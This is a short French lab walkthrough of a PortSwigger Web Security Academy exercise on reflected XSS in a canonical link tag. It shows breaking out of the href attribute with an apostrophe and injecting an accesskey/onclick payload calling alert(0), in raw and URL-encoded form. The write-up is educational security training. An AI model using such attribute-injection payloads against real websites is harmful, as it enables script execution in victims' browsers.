---
icon: code
---

# XSS réfléchi dans la balise canonical

### Reflected XSS in canonical link tag

{% embed url="https://portswigger.net/web-security/cross-site-scripting/contexts/lab-canonical-link-tag" %}

Balise `canonical` qui reflète dans son `href` la valeur fournie dans l’URL (les chevrons `<` et `>` sont échappés).\
Objectif : injecter un **attribut** exécutable qui appelle `alert()` sur la page d’accueil.

* On voit dans le code source qu’il y a une balise `canonical` qui prend le `href` depuis ce que l’on met dans l’URL.

<figure><img src="../../.gitbook/assets/{F3AD865D-19B8-48E4-BA9F-E115C70846BC}.png" alt=""><figcaption></figcaption></figure>

* On peut sortir avec une apostrophe : `' hacking` => `%27hacking`.

```javascript
' hacking
%27hacking
```

<figure><img src="../../.gitbook/assets/{5B4BCBFF-08E0-4660-8E28-08B7703D64CE}.png" alt=""><figcaption></figcaption></figure>

* On peut utiliser `accesskey` pour que l’appui sur une touche déclenche l’action : `'accesskey='x' onclick='alert(0)`.

```javascript
'accesskey='x'onclick='alert(0)
/?%27accesskey=%27x%27onclick=%27alert(0)
```

<figure><img src="../../.gitbook/assets/{0741082D-3D48-4AB6-AF59-8801A352DEFC}.png" alt=""><figcaption></figcaption></figure>

Action indiquée :

```javascript
ALT + X
```

<figure><img src="../../.gitbook/assets/{D9546137-678A-412E-A94E-C728520F3838}.png" alt=""><figcaption></figcaption></figure>
